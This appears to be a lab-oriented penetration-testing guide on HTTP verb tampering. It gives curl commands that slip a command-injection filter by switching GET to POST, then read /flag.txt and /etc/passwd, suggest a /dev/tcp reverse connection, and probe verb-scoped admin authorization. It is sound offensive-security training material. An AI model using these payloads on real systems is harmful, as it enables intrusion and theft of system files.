> **Purpose:** a security filter is only as strong as the request path it inspects. When an application validates one HTTP method but executes through a method-agnostic superglobal, switching verbs moves the payload around the filter without changing the sink. The same asymmetry breaks method-scoped authorization, which is why verb tampering is both an injection bypass and an authentication bypass.

## Detect the filter

### Step 01 — Establish the baseline and read the denial

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -i "http://<TARGET_IP>/index.php?filename=test.txt"
curl -sS -i "http://<TARGET_IP>/index.php?filename=test%3B" | grep -Ei "denied|malicious|invalid|HTTP/"
curl -sS -i "http://<TARGET_IP>/index.php?filename=test%7C" | grep -Ei "denied|malicious|invalid|HTTP/"
```

**Look for:** a normal response for the benign value, then a stable refusal string such as `Malicious Request Denied!` for the metacharacters, usually with HTTP 200 because the application renders the error itself.
**Decision:** metacharacters are filtered → Step 02. They execute already → go straight to the injection page for the matching class (Command Injection, SQL Injection).
**Next:** Step 02.
**Common mistake:** treating a 200 as success. A filter rejection served by PHP still returns 200; read the body, not just the status.
**Evidence:** the benign response, the exact denial string, and the characters that triggered it.

### Step 02 — Map which verbs reach the handler

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
for verb in GET POST PUT DELETE HEAD OPTIONS TRACE; do
  printf '%-7s ' "$verb"
  curl -s -o /dev/null -w '%{http_code}\n' -X "$verb" "http://<TARGET_IP>/index.php"
done
curl -sS -i -X OPTIONS "http://<TARGET_IP>/index.php" | grep -i allow
```

**Look for:** which verbs return `200`/`405`/`403`, and an `Allow:` header on `OPTIONS`. Verbs that reach the same page are candidate bypass paths.
**Decision:** `POST` or `PUT` is accepted → Step 03. Every verb is enforced uniformly → try payload-level encoding instead, or a different parameter.
**Next:** Step 03.
**Common mistake:** assuming `405` means the verb is unusable. Some front ends block it while the backend framework behind a proxy still routes it.
**Evidence:** the verb/status table and the `Allow` header.

## Bypass the filter

### Step 03 — Find the parameter-scope mismatch

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

Send the same parameter through each method and compare. A filter that reads `$_GET` while the sink reads `$_REQUEST` is the classic case: the value is checked in one array and executed from another.

```bash
curl -sS "http://<TARGET_IP>/index.php?filename=test%3B" | grep -Ei "denied|malicious"
curl -sS -X POST -d "filename=test%3B" "http://<TARGET_IP>/index.php" | grep -Ei "denied|malicious"
curl -sS -X POST --data-urlencode "filename=test;" "http://<TARGET_IP>/index.php" | head -20
```

**Look for:** the denial on `GET` but a different response on `POST` with the identical value. That difference is the filter boundary.
**Decision:** the `POST` value is not denied → Step 04. Both are denied → the filter covers both arrays; look for a parameter-name variant or encoding instead.
**Next:** Step 04.
**Common mistake:** letting `curl -d` re-encode the payload. `--data-urlencode` sends exactly the characters you intend; quote and encode deliberately.
**Evidence:** the two requests side by side and the differing response.

### Step 04 — Confirm execution with a benign side-effect

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** the endpoint accepts commands or file paths. Use a harmless marker command first; do not start with a destructive payload.

```bash
curl -sS -X POST -d "filename=file1%3B+touch+file2%3B" "http://<TARGET_IP>/index.php"
curl -sS "http://<TARGET_IP>/index.php?filename=file1" | grep -E "file1|file2"
curl -sS "http://<TARGET_IP>/" | grep -E "file1|file2"
```

**Look for:** the marker file appearing in a directory listing or the page output. That proves the separator survived and the shell ran.
**Decision:** the marker appears → Step 05. No marker but no denial → the sink may be blind; set up an out-of-band listener or a timestamp side-effect.
**Next:** Step 05.
**Common mistake:** assuming `touch` output is visible. `touch` prints nothing; prove it through a listing or a follow-up `ls`.
**Evidence:** the request, the listing showing the marker, and the exact separator used.

### Step 05 — Escalate to a readable artifact

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** confirmed command execution. Copying a file changes the target; remove it afterwards.

```bash
curl -sS -X POST -d "filename=file%3B+cp+/flag.txt+./" "http://<TARGET_IP>/index.php"
curl -sS "http://<TARGET_IP>/flag.txt"
curl -sS -X POST -d "filename=file%3B+cat+/etc/passwd" "http://<TARGET_IP>/index.php" | head
```

**Look for:** the copied file fetching over plain HTTP, or command output reflected into the response.
**Decision:** the file reads → capture it and move to local enumeration. Copy is blocked → use `cat` or write to `/dev/tcp` for a reverse connection.
**Next:** local enumeration.
**Common mistake:** copying into a directory the web server cannot read, or one that blocks dotfiles. Use the document root shown by the app.
**Evidence:** the payload, the HTTP fetch of the artifact, and the cleanup command (`rm`).

### Step 06 — Test method-scoped authorization

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** an authenticated area. This checks whether protection is attached to a verb instead of a route; it does not defeat the login itself.

```bash
curl -sS -o /dev/null -w '%{http_code}\n' "http://<TARGET_IP>/admin/"
curl -sS -o /dev/null -w '%{http_code}\n' -X POST "http://<TARGET_IP>/admin/"
curl -sS -o /dev/null -w '%{http_code}\n' -X HEAD "http://<TARGET_IP>/admin/"
curl -sS -i -X TRACE "http://<TARGET_IP>/admin/" | head -5
```

**Look for:** `401`/`403` on `GET` but `200` or a redirect to the protected content on another verb. A `TRACE` echo is a separate finding.
**Decision:** another verb reaches the page → the auth rule uses `<Limit GET>` or a verb-specific `<allow>`; document the bypass. All verbs return `401` → the rule is method-agnostic.
**Next:** report the configuration weakness; use the content you reached.
**Common mistake:** calling a `200` an authorization bypass without proving it returns the protected body. A generic 200 error page is not access.
**Evidence:** the verb/status/body comparison and the configuration pattern inferred from it.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| `GET` denied, `POST` accepted | Switch the verb (Step 03) | Re-send the same verb with more encoding |
| Marker file appears | Escalate to artifact read (Step 05) | Start with a destructive command |
| Sink is blind | Use OOB or timestamps | Assume failure from an empty response |
| `401` on `GET` only | Test other verbs (Step 06) | Declare the admin area secure |
| `TRACE` echoes input | Report it separately | Treat it as the same bug |
| All verbs filtered | Try payload encoding or another parameter | Stop at the first denial |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `POST` returns `405` | Server or proxy blocks the verb | Try `PUT`, or a verb the `Allow` header lists |
| Payload arrives encoded | `curl -d` re-encoded it | Use `--data-urlencode` and pre-encode `%3B` |
| No marker, no denial | Sink is blind | Use a listener, DNS callback, or timestamp |
| Copied file returns `403` | Web server denies it | Copy to the app's own upload or cache directory |
| `HEAD` shows `200` | Header-only response | Fetch the body with `GET` to confirm content |
| Auth bypass seems to work | Generic 200 error page | Compare the body, not just the status |

## Evidence

- The benign request and the exact denial signature of the filter.
- The verb/status matrix and the `Allow` header.
- The paired requests that show the scope mismatch.
- The marker command and the listing that proves execution.
- The artifact read, the cleanup command, and any auth-bypass response body.
- The inferred server configuration (`<Limit GET>`, `<http-method>`, verb-scoped `<allow>`).

## References

- `curl --help`, `man curl`.
- OWASP: <https://owasp.org/www-project-web-security-testing-guide/>
- Apache `<Limit>` / `<LimitExcept>`: <https://httpd.apache.org/docs/2.4/mod/core.html#limitexcept>
- Tomcat security constraints: <https://tomcat.apache.org/tomcat-9.0-doc/config/context.html>

## Verification note

Commands were adapted from the private lotus-vault field notes and checked against the locally installed `curl`. No target was contacted, so every step is **Documented**. Whether a verb reaches the handler, and whether a filter covers every superglobal, is environment dependent; Steps 03–06 are **Advanced** and change or probe the target. Payload-level evasion for a specific injection class (encoding, comments, alternate separators) belongs on the Command Injection, SQL Injection and XSS pages rather than here.
